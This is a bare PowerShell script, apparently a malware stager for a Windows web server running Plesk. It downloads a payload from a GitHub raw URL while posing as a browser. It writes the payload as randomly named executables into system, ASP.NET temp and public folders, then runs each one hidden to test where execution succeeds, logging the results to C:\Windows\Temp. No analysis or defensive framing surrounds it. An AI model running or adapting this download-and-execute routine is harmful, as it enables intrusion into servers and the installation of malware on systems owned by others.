$ErrorActionPreference='Continue'
$log='C:\Windows\Temp\probe.out'
Set-Content -Path $log -Value "START"
try{
  [Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12
  $wc=New-Object System.Net.WebClient
  $wc.Headers.Add('User-Agent','Mozilla/5.0')
  $b=$wc.DownloadData('https://raw.githubusercontent.com/mikekommas/nemesiis-assets/main/q3.b64')
  Add-Content $log ("LEN="+$b.Length)
  $dirs=@('C:\ProgramData\Plesk','C:\ProgramData','C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files','C:\Users\Public','C:\Windows\Temp')
  foreach($d in $dirs){
    $f=Join-Path $d ('q_'+[guid]::NewGuid().ToString('N').Substring(0,8)+'.exe')
    try{
      [IO.File]::WriteAllBytes($f,$b)
      $e1=Test-Path $f
      Remove-Item 'C:\Windows\Temp\setup.log' -ErrorAction SilentlyContinue
      $p=Start-Process -FilePath $f -PassThru -WindowStyle Hidden
      $null=$p.WaitForExit(20000)
      $setup=Test-Path 'C:\Windows\Temp\setup.log'
      $e2=Test-Path $f
      Add-Content $log ($d+" wrote="+$e1+" post="+$e2+" setup="+$setup)
      if($setup){ break }
    }catch{ Add-Content $log ($d+" ERR "+$_.Exception.Message) }
  }
}catch{ Add-Content $log ("ERR "+$_.Exception.Message) }
Add-Content $log "DONE"
